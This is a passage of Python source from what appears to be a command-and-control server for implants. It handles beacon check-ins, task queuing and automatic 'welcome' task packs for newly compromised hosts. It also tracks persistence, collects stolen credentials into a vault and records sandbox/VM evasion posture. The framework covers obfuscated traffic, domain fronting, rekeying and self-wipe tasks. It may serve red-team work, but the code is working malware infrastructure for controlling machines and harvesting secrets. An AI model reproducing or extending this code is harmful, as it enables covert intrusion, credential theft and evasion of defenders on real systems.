            if not tag:
                continue
            if tag.lower() in worn:
                continue
            value = facts.get(rule.get("field", ""), "").lower()
            ok = False
            if rule.get("contains") and str(rule["contains"]).lower() in value:
                ok = True
            if rule.get("prefix") and value.startswith(str(rule["prefix"]).lower()):
                ok = True
            if not ok:
                continue
            jobs.append((rule["id"], tag))
            worn.add(tag.lower())
        for rule_id, tag in jobs:
            now = _now()
            with self._lock:
                record = self.agents.get(agent_id)
                if record is None:
                    continue
                tags = [str(t) for t in record.get("tags", [])]
                if tag.lower() in {t.lower() for t in tags}:
                    continue
                tags.append(tag)
                record["tags"] = sorted(tags)
                rule = self.tagrules.get(rule_id)
                if rule is not None:
                    rule["fires"] += 1
                    rule["last_fire"] = now
                    rule["last_agent"] = agent_id
                self.tagrule_fired.setdefault(rule_id, set()).add(agent_id)
            self.emit("agent.tags", agent_id, data={"tags": [tag],
                                                    "mode": "add",
                                                    "rule": rule_id})

    def _fire_onboards(self, agent_id: str, is_new: bool) -> None:
        """Queue the welcome packs that match the arrival of a host.

        The rules are the rules of the Go registry: a pack that goes
        once answers only the first hello of each host, a returning host
        answers the other packs as long as the cooldown has passed, and
        the stage of a pack goes to the same queue as every task, so the
        host sees no difference.
        """
        with self._lock:
            packs = [dict(p) for p in self.onboards.values()]
            tags = [str(t) for t in self.agents.get(agent_id, {}).get("tags", [])]
        now = _now()
        jobs: List[Tuple[str, List[Dict[str, Any]]]] = []
        for pack in packs:
            if pack["once"] and not is_new:
                continue
            fired = self.onboard_fired.get(pack["id"], {}).get(agent_id, 0.0)
            if pack["once"] and fired:
                continue
            if not pack["once"] and not is_new:
                cooldown = int(pack.get("cooldown") or 3600)
                if fired and now - fired < cooldown:
                    continue
            if pack.get("tag") and pack["tag"] not in tags:
                continue
            if pack.get("prefix") and not agent_id.startswith(pack["prefix"]):
                continue
            jobs.append((pack["id"], [dict(s) for s in pack["stages"]]))
        for pack_id, stages in jobs:
            queued = 0
            for stage in stages:
                try:
                    self._queue_task(agent_id, str(stage["kind"]),
                                     dict(stage.get("args") or {}),
                                     source=f"onboard:{pack_id}")
                    queued += 1
                except Exception:
                    pass
            with self._lock:
                pack = self.onboards.get(pack_id)
                if pack is not None:
                    pack["fires"] += 1
                    pack["last_fire"] = now
                    pack["last_agent"] = agent_id
                self.onboard_fired.setdefault(pack_id, {})[agent_id] = now
            self.emit("onboard.fired", agent_id,
                      data={"playbook": pack_id, "queued": queued})

    def _agent_loop(self, stream: netio.Stream, result: handshake.HandshakeResult, addr: str) -> None:
        sess = result.session
        agent_id = result.peer_id
        self._register_agent(agent_id, result.meta, addr, caps=list(result.caps),
                              version=result.version,
                              implant_version=result.implant_version, abi=result.abi)
        try:
            while not self._stop.is_set():
                raw = stream.recv_frame()
                msg_type, msg = sess.decrypt_message(raw)
                if not self._agent_frame(stream, sess, agent_id, msg_type, msg):
                    break
        except (netio.StreamError, session.SessionError, OSError, ValueError):
            pass
        finally:
            # The beacon closes its connection after every cycle, so a closed
            # link does not mean a dead agent: it is offline once it has been
            # quiet for longer than the grace period.
            went_offline = False
            with self._lock:
                record = self.agents.get(agent_id)
                if record is not None:
                    record["last_seen"] = _now()
                    if _now() - int(record.get("last_seen", 0)) > OFFLINE_GRACE:
                        record["state"] = "offline"
                        went_offline = True
            if went_offline:
                self.emit("agent.offline", agent_id)
            stream.close()

    def _agent_frame(self, stream: Any, sess: Any, agent_id: str,
                     msg_type: int, msg: Dict[str, Any]) -> bool:
        """Handle one frame of an agent.  False ends the session.

        The loop of the socket transport and the batch of the mail and the
        object transport share this, so an agent behaves the same way on
        every transport.
        """
        if msg_type == wire.MsgType.HEARTBEAT:
            # The cheap signal of a beacon that is alive but between two
            # check-ins: the version of the implant, the module ABI it
            # speaks and how much work it is carrying.
            self._heartbeat(agent_id, msg)
            return True
        if msg_type == wire.MsgType.CHECKIN:
            # The implant says who it is running as: the inventory
            # has to show the truth, not the account it started with.
            identity = ""
            if isinstance(msg.get("impersonation"), str):
                identity = str(msg.get("impersonation") or "")
            with self._lock:
                record = self.agents.get(agent_id)
                if record is not None:
                    record["last_seen"] = _now()
                    record["state"] = "online"
                    record["impersonation"] = identity
            batch = self._take_tasks(agent_id)
            # The cadence the server pushes is the one the operator
            # configured for this agent.
            with self._lock:
                record = self.agents.get(agent_id) or {}
                sleep = int(record.get("sleep", self.sleep))
                jitter = int(record.get("jitter", self.jitter))
                obfuscate = bool(record.get("obfuscate", True))
                route = self.routes.get(agent_id)
            body = {
                "tasks": batch,
                "sleep": sleep,
                "jitter": jitter,
                "obf": obfuscate,
                "server_time": _now(),
            }
            # The route of the agent travels with the batch: the
            # beacon learns which transport it speaks and in which
            # order it may fall back.
            if route:
                body["route"] = {
                    "primary": route.get("primary", ""),
                    "fallback": list(route.get("fallback") or []),
                    "front": route.get("front", ""),
                    "inspect": bool(route.get("inspect", False)),
                    "http_path": route.get("http_path", ""),
                    "ws_path": route.get("ws_path", ""),
                }
            # Rotation order is part of the protocol: the REKEY frame is
            # sealed with the OLD key set, written first, and only then
            # does the server switch. The peer sees REKEY at the old
            # counter, applies it, resets to 0 and opens TASK_BATCH with
            # the new key set as its first frame.
            if self.rekey_after and sess.needs_rekey(self.rekey_after):
                seed = crypto.random_bytes(32)
                stream.send_frame(sess.encrypt(wire.MsgType.REKEY, {"seed": seed}))
                sess.apply_rekey(seed)
            # Cancels sit between REKEY and TASK_BATCH: they are sealed
            # with whatever keys are current, and must arrive before the
            # batch whose tasks they refer to.
            with self._lock:
                cancels = self.pending_cancels.pop(agent_id, [])
            for task_id in cancels:
                stream.send_frame(sess.encrypt(wire.MsgType.TASK_CANCEL, {"id": task_id}))
            stream.send_frame(sess.encrypt(wire.MsgType.TASK_BATCH, body))
        elif msg_type == wire.MsgType.RESULT:
            self._complete_task(msg)
        elif msg_type == wire.MsgType.BYE:
            return False
        elif msg_type == wire.MsgType.PING:
            stream.send_frame(sess.encrypt(wire.MsgType.PONG, {"ts": msg.get("ts", 0)}))
        elif msg_type == wire.MsgType.REKEY:
            seed = msg.get("seed", b"")
            if isinstance(seed, (bytes, bytearray)) and len(seed) == 32:
                sess.apply_rekey(bytes(seed))
        elif msg_type == wire.MsgType.PADDING:
            # Padding frames carry random bytes and are ignored.
            pass
        else:
            return False
        return True

    PERSIST_KINDS = (
        "persist", "unpersist", "persist.list", "persist.verify",
        "persist.migrate", "persist.health",
        # The exit takes the entries with it.
        "exit", "kill",
    )

    def _persistence_result(self, task: Dict[str, Any], task_id: str) -> None:
        """Keep the persistence record of an agent, from what it reported.

        The beacon is the only side that knows what is really on the
        machine, so its report is the record.  A task that failed keeps the
        old record: a failed verification must not wipe the truth.
        """
        if str(task.get("kind", "")) not in self.PERSIST_KINDS:
            return
        meta = task.get("meta") or {}
        entries = meta.get("persist")
        if not isinstance(entries, list):
            return
        agent_id = str(task.get("agent_id", ""))
        with self._lock:
            record = self.agents.get(agent_id)
            if record is None:
                return
            record["persist"] = [dict(entry) for entry in entries]
        broken = len([e for e in entries if isinstance(e, dict) and e.get("state") == "broken"])
        methods = sorted({str(e.get("technique", "")) for e in entries if isinstance(e, dict)})
        self.emit("persist.updated", agent_id, task_id=task_id,
                  data={"entries": len(entries), "broken": broken, "methods": methods})
        if broken:
            self.emit("persist.broken", agent_id, task_id=task_id,
                      data={"broken": broken, "total": len(entries)})

    def _redact_credentials(self, meta: Dict[str, Any]) -> Optional[List[Dict[str, Any]]]:
        """Take the value out of the material of a result.

        The task record and the event stream keep the shape of the
        material and lose the value: the vault is the place for the value,
        and the vault is the place the operator asked for it.  The entries
        that carried a value are returned, so they can go into the vault.
        """
        entries = meta.get("creds")
        if not isinstance(entries, list):
            return None
        collected: List[Dict[str, Any]] = []
        redacted: List[Dict[str, Any]] = []
        for entry in entries:
            if not isinstance(entry, dict):
                continue
            copy = dict(entry)
            secret = str(copy.get("secret", "") or "")
            if secret:
                # A copy of its own: the record that goes into the vault
                # keeps the value, the record that stays in the task does
                # not.
                collected.append(dict(entry))
            copy["secret"] = ""
            copy["redacted"] = True
            redacted.append(copy)
        meta["creds"] = redacted
        return collected

    def _creds_result(self, task: Dict[str, Any], task_id: str,
                      entries: List[Dict[str, Any]]) -> None:
        """Keep the material of an agent in the vault.

        The value never reaches the event stream: the vault is the place
        for it, and the console asks for it there.
        """
        if str(task.get("kind", "")) != "creds":
            return
        agent_id = str(task.get("agent_id", ""))
        collected = 0
        with self._lock:
            for entry in entries:
                if not isinstance(entry, dict):
                    continue
                secret = str(entry.get("secret", "") or "")
                if not secret:
                    continue
                record = {
                    "id": f"cred-{len(self.credentials) + 1}",
                    "agent_id": agent_id,
                    "source": str(entry.get("source", "")),
                    "account": str(entry.get("account", "")),
                    "target": str(entry.get("target", "")),
                    "kind": str(entry.get("kind", "")),
                    "secret": secret,
                    "digest": hashlib.sha256(secret.encode()).hexdigest(),
                    "confidence": int(entry.get("confidence", 0) or 0),
                    "note": str(entry.get("note", "")),
                    "collected": _now(),
                }
                self.credentials.append(record)
                collected += 1
        # The event carries the shape of the material and never the value.
        self.emit("creds.collected", agent_id, task_id=task_id,
                  data={"collected": collected, "dropped": 0})

    EVADE_KINDS = (
        "evade.report", "evade.posture", "evade.profile", "evade.shape",
        "evade.killswitch", "hygiene.memory", "hygiene.process",
        "host.guide",
    )

    def _posture_result(self, task: Dict[str, Any], task_id: str) -> None:
        """Keep the posture of an agent, from what it reported.

        The beacon is the only side that knows what the host looks like, so
        its report is the record.  A task that says nothing about the
        posture leaves the record alone.
        """
        if str(task.get("kind", "")) not in self.EVADE_KINDS:
            return
        meta = task.get("meta") or {}
        posture = meta.get("posture")
        if not isinstance(posture, dict):
            return
        agent_id = str(task.get("agent_id", ""))
        with self._lock:
            record = self.agents.get(agent_id)
            if record is None:
                return
            record["posture"] = dict(posture)
        self.emit("posture.updated", agent_id, task_id=task_id, data={
            "label": posture.get("label", ""),
            "virtual": bool(posture.get("virtual")),
            "lab": bool(posture.get("lab")),
            "sandbox": bool(posture.get("sandbox")),
            "confidence": int(posture.get("confidence", 0) or 0),
            "silent": bool(meta.get("posture_silent")),
        })
        switch = meta.get("killswitch")
        if isinstance(switch, dict) and switch.get("armed"):
            self.emit("killswitch.armed", agent_id, task_id=task_id, data={"armed": True})

    def _canary_result(self, task: Dict[str, Any], task_id: str) -> None:
        """Keep the ledger of the tripwires, from what the host reported.

        The verdicts travel in the metadata of the answer as one short
        string ("c-0001=intact;c-0002=changed"), so the ledger and the
        answer the operator reads cannot disagree.
        """
        if str(task.get("kind", "")) != "canary.check":
            return
        meta = task.get("meta") or {}
        states = str(meta.get("canary_states", "") or "")
        if not states:
            return
        agent_id = str(task.get("agent_id", ""))
        changed = 0
        with self._lock:
            for part in states.split(";"):
                part = part.strip()
                if not part:
                    continue
                canary_id, _, rest = part.partition("=")
                canary_id = canary_id.strip()
                state, _, text = rest.partition(":")
                state = state.strip()
                if canary_id not in self.canaries:
                    continue
                entry = self.canaries[canary_id]
                if entry.get("agent_id") and agent_id and entry["agent_id"] != agent_id:
                    continue
                if state not in ("intact", "changed", "missing"):
                    continue
                entry["state"] = state
                entry["verdict"] = text.strip()
                entry["checked_at"] = _now()
                if state == "missing":
                    entry["note"] = "the file of the canary is gone"
                elif state == "changed":
                    entry["note"] = "the file of the canary was touched"
                else:
                    entry["note"] = ""
                changed += 1
        if changed:
            self.emit("canary.checked", agent_id, task_id=task_id, data={
                "canaries": changed,
            })

    def _baseline_result(self, task: Dict[str, Any], task_id: str) -> None:
        """Keep the baseline: what the implant saw, written into the ledger.

        The findings travel in the metadata of the answer as one short
        JSON string, so the baseline and the answer the operator reads
        cannot disagree.
        """
        if str(task.get("kind", "")) != "baseline.look":
            return
        meta = task.get("meta") or {}
        raw = str(meta.get("baseline_snaps", "") or "")
        if not raw:
            return
        try:
            snaps = json.loads(raw)
        except json.JSONDecodeError:
            return
        if not isinstance(snaps, list):
            return
        agent_id = str(task.get("agent_id", ""))
        drifts: List[Dict[str, Any]] = []
        changed = 0
        with self._lock:
            for snap in snaps:
                if not isinstance(snap, dict):
                    continue
                path = str(snap.get("path", "") or "")
                if not path:
                    continue
                entry = _baseline_find(self.baseline, agent_id, path)
                if entry is None:
                    continue
                before = str(entry.get("sha256", "") or "")
                seen = _now()
                exists = bool(snap.get("exists"))
                before_state = entry["state"]
                if not exists:
                    entry["state"] = "missing"
                    entry["sha256"] = ""
                    entry["size"] = 0
                    entry["last_note"] = "the file is gone"
                elif entry["state"] == "missing":
                    entry["state"] = "appeared"
                    entry["sha256"] = str(snap.get("sha256", "") or "")
                    entry["size"] = int(snap.get("size", 0) or 0)
                    entry["last_note"] = "the file is back"
                elif not before or before == str(snap.get("sha256", "") or ""):
                    entry["state"] = "present"
                    entry["sha256"] = str(snap.get("sha256", "") or "")
                    entry["size"] = int(snap.get("size", 0) or 0)
                    entry["last_note"] = "the file is as it was"
                else:
                    entry["state"] = "changed"
                    entry["sha256"] = str(snap.get("sha256", "") or "")
                    entry["size"] = int(snap.get("size", 0) or 0)
                    entry["changes"] = int(entry.get("changes", 0) or 0) + 1
                    entry["changed"] = seen
                    entry["last_note"] = "the file was touched"
                mtime = int(snap.get("mtime", 0) or 0)
                if mtime:
                    entry["mtime"] = mtime
                entry["seen"] = seen
                if entry["state"] != before_state and \
                        entry["state"] in ("changed", "missing", "appeared"):
                    drifts.append({
                        "id": entry["id"],
                        "agent_id": entry["agent_id"],
                        "path": entry["path"],
                        "state": entry["state"],
                        "before": before,
                        "after": entry["sha256"],
                        "note": entry["last_note"],
                    })
                changed += 1
        if changed:
            self.emit("baseline.checked", agent_id, task_id=task_id, data={
                "paths": changed,
            })
        if drifts:
            self.emit("baseline.drifted", agent_id, task_id=task_id, data={
                "drifted": len(drifts),
                "paths": [str(d["path"]) for d in drifts],
            })

    def _heartbeat(self, agent_id: str, msg: Dict[str, Any]) -> None:
        """Record a heartbeat of a beacon."""
        busy = 0
        try:
            busy = int(msg.get("busy", 0) or 0)
        except (TypeError, ValueError):
            busy = 0
        with self._lock:
            record = self.agents.get(agent_id)
            if record is None:
                return
            record["heartbeat"] = _now()
            record["busy"] = busy
            record["implant_version"] = str(msg.get("iver", "") or "")
            record["abi"] = int(msg.get("abi", 0) or 0)
            record["uptime"] = int(msg.get("up", 0) or 0)
        self.emit("agent.heartbeat", agent_id, data={
            "busy": busy,
            "implant_version": str(msg.get("iver", "") or ""),
            "abi": int(msg.get("abi", 0) or 0),
        })

    def _take_tasks(self, agent_id: str) -> List[Dict[str, Any]]:
        """The tasks of one agent, in the order they should be delivered.

        The queue is ordered by priority first and by age second: the work
        the operator marked as important goes first, and the rest keeps its
        order, so nothing starves behind a flood of low priority work.
        """
        out: List[Dict[str, Any]] = []
        with self._lock:
            if self.quiet:
                # The maintenance window: the beacon checks in and gets
                # nothing.
                return out
            if self.breakers.get(agent_id, 0) >= BREAKER_THRESHOLD:
                return out
            hold = self.holds.get(agent_id)
            if hold is not None and not hold.get("until"):
                # The hand of an operator on this queue: the work stays
                # here, waiting for the hand to lift.
                return out
            if hold is not None and float(hold["until"]) > _now():
                return out
            candidates = [t for t in self.tasks.values()
                          if t["agent_id"] == agent_id and t["state"] == "queued"
                          and int(t.get("not_before") or 0) <= _now()]
            candidates.sort(key=lambda t: (-int(t.get("priority", 0) or 0),
                                            t.get("created", 0)))
            for task in candidates:
                if len(out) >= 32:
                    break
                task["state"] = "delivered"
                task["delivered"] = _now()
                task["attempts"] = int(task.get("attempts", 0) or 0) + 1
                out.append({"id": task["id"], "kind": task["kind"], "args": task["args"]})
        if out:
            # What was handed out, in which order: the operator can see
            # that the urgent task really went first.
            self.delivery_log.append([t["id"] for t in out])
        for t in out:
            self.emit("task.delivered", agent_id, task_id=t["id"])
        return out

    def sweep_tasks(self, timeout_s: int) -> List[str]:
        """Fail the tasks that were delivered but never completed.

        Mirrors the Go server's sweep: a beacon that dies in the middle of
        a task leaves it in the "delivered" state, and the operator has to
        learn that instead of waiting forever.

        A task with a deadline of its own is cancelled when the deadline
        passes, and a task with a timeout of its own is measured by that
        timeout: the promise the operator made is kept by the server.
        """
        expired: List[str] = []
        with self._lock:
            now = _now()
            for task in self.tasks.values():
                if task["state"] != "queued":
                    continue
                deadline = int(task.get("deadline", 0) or 0)
                if deadline <= 0 or deadline > now:
                    continue
                task["state"] = "cancelled"
                task["err"] = "the deadline passed"
                task["completed"] = now
                expired.append(task["id"])
        for task_id in expired:
            self.emit("task.expired", task_id=task_id, data={})
        if timeout_s <= 0:
            return expired
        now = _now()
        cutoff = now - timeout_s
        failed: List[str] = []
        with self._lock:
            for task in self.tasks.values():
                if task["state"] != "delivered":
                    continue
                delivered = int(task.get("delivered", 0))
                if delivered == 0:
                    continue
                # A task with a timeout of its own is measured by it.
                limit = int(task.get("timeout", 0) or 0) or timeout_s
                if delivered > now - limit:
                    continue
                task["state"] = "failed"
                task["err"] = "the agent never answered"
                task["completed"] = _now()
                # A task that keeps failing ends up in the dead letter
                # queue: it is not run again without a decision.
                if int(task.get("attempts", 0) or 0) >= MAX_ATTEMPTS:
                    task["state"] = "dead"
                    self.breakers[task["agent_id"]] = self.breakers.get(
                        task["agent_id"], 0) + 1
                failed.append(task["id"])
        for task_id in failed:
            self.emit("task.timeout", task_id=task_id, data={})
        return expired + failed

    # The kinds that end an engagement on a host.  They are refused to
    # everybody but an admin, whichever path the task travels.
    FORENSIC_GUARDED = ("wipe.self", "decommission", "wipe.deadman")

    def _forensic_guard(self, role: str, kind: str) -> str:
        """The reason a task must not be queued to this role, or ""."""
        if kind not in self.FORENSIC_GUARDED:
            return ""
        if self.ROLE_RANK.get(role, 0) >= self.ROLE_RANK.get("admin", 3):
            return ""
        return (f"the task {kind!r} ends the engagement on the host: it requires "
                "the role admin")

    def _refusal(self, agent_id: str, kind: str) -> str:
        """The reason a task must not be queued, or an empty string.

        The checks live in one place, because every kind of task goes
        through the same door: a burned agent refuses work, and an agent
        that advertised its capabilities is never asked for anything else.
        An agent that advertised nothing (an older beacon) may be asked for
        everything, exactly as the Go server does.
        """
        with self._lock:
            record = self.agents.get(agent_id)
            if record is None:
                return f"unknown agent {agent_id!r}"
            if record.get("panicked"):
                return f"agent {agent_id} was panicked and accepts no further work"
            caps = list(record.get("caps") or [])
        if caps and kind not in caps:
            return f"agent {agent_id} does not support the task kind {kind!r}"
        return ""

    def _artifact_sweep_locked(self) -> List[str]:
        """Retention, mirrored from the Go artifact store's Sweep.

        The caller holds the lock.  Zero values mean unlimited: age is
        measured on the last write, size evicts the oldest first.
        Returns the names that were removed, oldest first.
        """
        policy = self.artifact_policy
        removed: List[str] = []
        max_age = int(policy.get("max_age_days", 0) or 0)
        if max_age > 0:
            cutoff = _now() - max_age * 86400
            for name in sorted(self.artifacts,
                               key=lambda n: self.artifacts[n].get("updated", 0)):
                if float(self.artifacts[name].get("updated", 0) or 0) < cutoff:
                    removed.append(name)
            for name in removed:
                self.artifacts.pop(name, None)
        max_bytes = int(policy.get("max_total_bytes", 0) or 0)
        if max_bytes > 0:
            total = sum(int(r.get("size", 0) or 0) for r in self.artifacts.values())
            for name in sorted(self.artifacts,
                               key=lambda n: self.artifacts[n].get("updated", 0)):
                if total <= max_bytes:
                    break
                total -= int(self.artifacts[name].get("size", 0) or 0)
                removed.append(name)
                self.artifacts.pop(name, None)
        return removed

    def _queue_task(self, agent_id: str, kind: str,
                    task_args: Dict[str, Any],
                    deadline: int = 0, timeout: int = 0, not_before: int = 0,
                    by: str = "", source: str = "") -> Dict[str, Any]:
        """Queue a task and announce it.

        The trace id follows the task from this call to the result, so the
        operator can grep for it.  The deadline is the moment after which
        the task is not worth running, and the timeout is how long it may
        run: the beacon is told the bound so it can stop the work itself.
        The ledger keeps who asked and which shelf the task came from.
        """
        task_args = dict(task_args or {})
        if timeout and "timeout" not in task_args:
            task_args["timeout"] = int(timeout)
        task = {
            "id": new_id("t"),
            "agent_id": agent_id,
            "kind": kind,
            "args": task_args,
            "state": "queued",
            "code": 0,
            "out": b"",
            "err": "",
            "created": _now(),
            "trace_id": secrets.token_hex(8),
            "attempts": 0,
            "priority": 0,
            "deadline": int(deadline or 0),
            "not_before": int(not_before or 0),
            "timeout": int(timeout or 0),
        }
        if by:
            task["by"] = str(by)[:64]
        if source:
            task["source"] = str(source)[:64]
        with self._lock:
            self.tasks[task["id"]] = task
            # the dwell sees the work, not the result: a task is one moment,
            # and its result is the end of that moment rather than a second
            self._dwell_record(agent_id, {
                "at": task.get("created") or _now(),
                "kind": kind,
                "stage": _dwell_stage(kind),
                "task": task["id"],
            })
            self._ledger_seq += 1
            self.task_ledger.append({
                "seq": self._ledger_seq,
                "task_id": task["id"],
                "agent_id": agent_id,
                "kind": kind,
                "by": str(by)[:64],
                "source": str(source)[:64],
                "at": _now(),
            })
            if len(self.task_ledger) > 256:
                del self.task_ledger[:len(self.task_ledger) - 256]
        self.emit("task.queued", agent_id, task_id=task["id"], data={"kind": kind})
        return task

    @staticmethod
    def _ledger_digest(entries: List[Dict[str, Any]]) -> str:
        """The canonical digest of the ledger: every line is hashed over
        the hash of the line before it, so a changed line changes
        everything after it."""
        prev = "0" * 64
        for entry in entries:
            line = json.dumps(entry, sort_keys=True,
                              separators=(",", ":")).encode()
            prev = hashlib.sha256(prev.encode() + line).hexdigest()
        return prev

    def _wait_task(self, task_id: str, timeout: float = 30.0) -> Dict[str, Any]:
        """Wait for a task to finish, the way the console does."""
        deadline = time.time() + timeout
        while time.time() < deadline:
            with self._lock:
                task = self.tasks.get(task_id)
                if task is None:
                    return {"state": "failed", "code": 0, "out": b"", "err": "gone"}
                if task.get("state") in ("done", "failed", "cancelled"):
                    return dict(task)
            time.sleep(0.05)
        with self._lock:
            task = self.tasks.get(task_id) or {}
        return dict(task)

    def _run_workflow(self, run_id: str, workflow: Dict[str, Any],
                      params: Dict[str, str]) -> None:
        """Walk the steps of a workflow, the way the Go hub does.

        The run happens in the background: the implant answers when it
        checks in again, and the console does not wait for it.
        """
        steps = _expand_workflow_steps(workflow.get("steps") or [], params)
        report: List[str] = []
        collected: List[str] = []
        last_ok = True
        last_code = 0
        with self._lock:
            run = self.workflow_runs.get(run_id)
            if run is None:
                return
            run["state"] = "running"
        for index, step in enumerate(steps):
            entry: Dict[str, Any] = {"index": index, "kind": str(step.get("kind", "")),
                                     "ok": True, "code": 0}
            kind = step.get("kind")
            if kind == "wait":
                seconds = int(step.get("seconds", 0) or 0)
                entry["detail"] = f"{seconds} seconds"
                if seconds > 0:
                    time.sleep(min(seconds, 5))
            elif kind == "condition":
                condition = str(step.get("condition", ""))
                entry["detail"] = condition
                if condition == "failed":
                    last_ok = not last_ok
                elif condition.startswith("code=="):
                    last_ok = condition[len("code=="):].strip() == str(last_code)
                entry["ok"] = last_ok
                if not last_ok:
                    entry["skipped"] = True
                    entry["detail"] = condition + " was not met"
            elif kind == "report":
                entry["detail"] = str(step.get("title", "report"))
                report.append("## " + entry["detail"] + "\n")
                report.append("\n".join(collected) or "_nothing yet_")
                report.append("")
            else:
                agent = str(step.get("agent", ""))
                task_kind = str(step.get("task_kind", ""))
                problem = self._refusal(agent, task_kind) if task_kind else "no task kind"
                if problem:
                    entry["ok"] = False
                    entry["detail"] = problem
                else:
                    task = self._queue_task(agent, task_kind, step.get("args") or {})
                    entry["task_id"] = task["id"]
                    result = self._wait_task(task["id"])
                    entry["state"] = result.get("state", "done")
                    entry["code"] = int(result.get("code", 0) or 0)
                    out = result.get("out", b"")
                    text = out.decode("utf-8", "replace") if isinstance(out, bytes) else str(out)
                    entry["output"] = text
                    entry["ok"] = entry["state"] == "done" and entry["code"] == 0
                    collected.append(text)
                last_ok = bool(entry["ok"])
                last_code = int(entry["code"])
            with self._lock:
                run = self.workflow_runs.get(run_id)
                if run is not None:
                    run["steps"].append(entry)
                    run["current"] = index + 1
                    if entry.get("skipped"):
                        run["state"] = "stopped"
                        run["finished"] = _now()
            self.emit("workflow.step", data={"workflow": workflow.get("name", ""),
                                             "run": run_id, "step": index,
                                             "kind": kind, "ok": entry.get("ok")})
            if entry.get("skipped"):
                break
        with self._lock:
            run = self.workflow_runs.get(run_id)
            if run is not None:
                if run.get("state") != "stopped":
                    run["state"] = "done"
                run["finished"] = _now()
                run["report"] = "\n".join(report)
        self.emit("workflow.finished", data={"workflow": workflow.get("name", ""),
                                             "run": run_id, "state": "done"})

    def _advance_chain(self, task_id: str, output: bytes) -> None:
        """Hand the output of a finished stage to the next one."""
        with self._lock:
            task = self.tasks.get(task_id)
            if task is None:
                return
            chain_id = task.get("chain_id")
            if not chain_id:
                return
            chain = self.chains.get(chain_id)
            if chain is None:
                return
            chain["stage"] += 1
            stage = chain["stage"]
            stages = chain["stages"]
            agent_id = chain["agent_id"]
            if stage >= len(stages):
                self.chains.pop(chain_id, None)
                finished = True
                next_task = None
                next_kind = ""
            else:
                finished = False
                nxt = stages[stage]
                args = _substitute_output(nxt.get("args") or {}, output)
                next_kind = str(nxt.get("kind", ""))
                next_task = None
        if not finished and next_task is None:
            # The lock is released before the task is queued: the queue
            # helper takes it itself.
            next_task = self._queue_task(agent_id, next_kind, args)
            with self._lock:
                next_task["chain_id"] = chain_id
                next_task["stage"] = stage
        if finished:
            self.emit("chain.done", task.get("agent_id", ""), task_id=task_id,
                      data={"chain": chain_id, "stages": stage})
        elif next_task is not None:
            self.emit("chain.stage", next_task["agent_id"], task_id=next_task["id"],
                      data={"chain": chain_id, "stage": stage,
                            "kind": next_task["kind"]})

    def _verify_attestation(self, report: bytes, attest: str) -> bool:
        """Check the signature of a report.

        The report is signed with the key of the agent over a label and
        the bytes of the report, so a signature over a frame is not a
        signature over a report.  The comparison is constant time.
        """
        want = crypto.attest(self.agent_psk, report).hex()
        return hmac.compare_digest(want, attest.strip().lower())

    def _complete_task(self, msg: Dict[str, Any]) -> None:
        task_id = str(msg.get("id", ""))
        out = msg.get("out", b"")
        if isinstance(out, (bytes, bytearray)):
            out = bytes(out)
        if bool(msg.get("partial", False)):
            # A streamed chunk: the task is still running, so the chunk is
            # appended and the consoles are told about it.
            with self._lock:
                task = self.tasks.get(task_id)
                if task is None:
                    return
                previous = task.get("out", b"")
                if not isinstance(previous, (bytes, bytearray)):
                    previous = str(previous).encode()
                task["out"] = bytes(previous) + out
                meta = {
                    k: v
                    for k, v in msg.items()
                    if k not in ("id", "code", "out", "err", "partial")
                    and isinstance(v, (str, bool, int, float))
                }
                if meta:
                    task["meta"] = meta
                size = len(task["out"])
                # A streamed chunk may carry the id of the session it
                # belongs to: the server keeps the list of open sessions.
                session_id = str(meta.get("session", "") or "")
                if session_id:
                    agent_id = str(task.get("agent_id", ""))
                    entry = self.open_sessions.get(session_id)
                    if entry is None:
                        entry = {"id": session_id, "agent_id": agent_id,
                                 "task_id": task_id, "opened": _now(),
                                 "last": _now(), "bytes": 0}
                        self.open_sessions[session_id] = entry
                    entry["last"] = _now()
                    entry["bytes"] = int(entry["bytes"]) + len(out)
            data: Dict[str, Any] = {"size": size}
            if meta:
                data["meta"] = meta
            if out:
                try:
                    data["output"] = out.decode()
                except UnicodeDecodeError:
                    data["binary"] = True
            self.emit("task.output", task_id=task_id, data=data)
            return
        with self._lock:
            task = self.tasks.get(task_id)
            if task is None:
                return
            if task["state"] != "cancelled":
                task["state"] = "done" if int(msg.get("code", 0)) == 0 else "failed"
            task["code"] = int(msg.get("code", 0))
            task["out"] = out
            # A finished "session.close" means the session is gone.
            if str(task.get("kind", "")) == "session.close":
                session_id = str((task.get("args") or {}).get("session", "") or "")
                if session_id:
                    self.open_sessions.pop(session_id, None)
            task["err"] = str(msg.get("err", ""))
            # The breaker of the host: a host that answers clears its
            # failures, a host that fails counts them, and a host that
            # fails too often in a row has its work parked.
            agent_id = str(task.get("agent_id", "") or "")
            if task["state"] == "failed":
                self.breakers[agent_id] = self.breakers.get(agent_id, 0) + 1
                if self.breakers[agent_id] >= BREAKER_THRESHOLD:
                    task["state"] = "dead"
                    task["err"] = task["err"] or "the host was not answering"
            elif agent_id:
                self.breakers[agent_id] = 0
            meta = {
                k: v
                for k, v in msg.items()
                if k not in ("id", "code", "out", "err")
                and isinstance(v, (str, bool, int, float, list, dict))
            }
            # The attestation of a report: the implant signs what it removed
            # with the key of the agent, and the server checks the signature
            # exactly like the Go server does.
            attest = str(msg.get("attest", "") or "")
            if attest:
                meta["attested"] = self._verify_attestation(out, attest)
            if meta:
                task["meta"] = meta
            # The value of a credential never reaches the task record or
            # the event stream: it goes to the vault.
            creds = self._redact_credentials(meta)
            task["completed"] = _now()
            snapshot = dict(task)
        raw = snapshot["out"]
        if not isinstance(raw, (bytes, bytearray)):
            raw = str(raw).encode()
        raw = bytes(raw)
        data = {
            "code": snapshot["code"],
            "state": snapshot["state"],
            "err": snapshot["err"],
            # Bounded preview, exactly like the Go server: a binary chunk is not
            # pushed to every watching console, and task.get has the real bytes.
            "size": len(raw),
        }
        if raw:
            preview = raw[:EVENT_OUTPUT_MAX]
            try:
                data["output"] = preview.decode("utf-8")
            except UnicodeDecodeError:
                data["binary"] = True
            if len(raw) > EVENT_OUTPUT_MAX:
                data["truncated"] = True
        if snapshot.get("meta"):
            data["meta"] = snapshot["meta"]
        self.emit("task.result", snapshot["agent_id"], task_id=task_id, data=data)
        # A persistence task reports what is installed on the host: the
        # server keeps the record, so the operator sees the coverage of the
        # fleet and hears about an entry that was removed behind their back.
        self._persistence_result(snapshot, task_id)
        # An evasion task reports how the implant sees the host: the server
        # keeps the last posture, so the operator does not have to run a
        # task to know what a machine is.
        self._posture_result(snapshot, task_id)
        # A check of the tripwires reports the verdict of every canary of
        # the host: the server writes them into its ledger.
        self._canary_result(snapshot, task_id)
        self._baseline_result(snapshot, task_id)
        # A credential task hands its material to the vault.
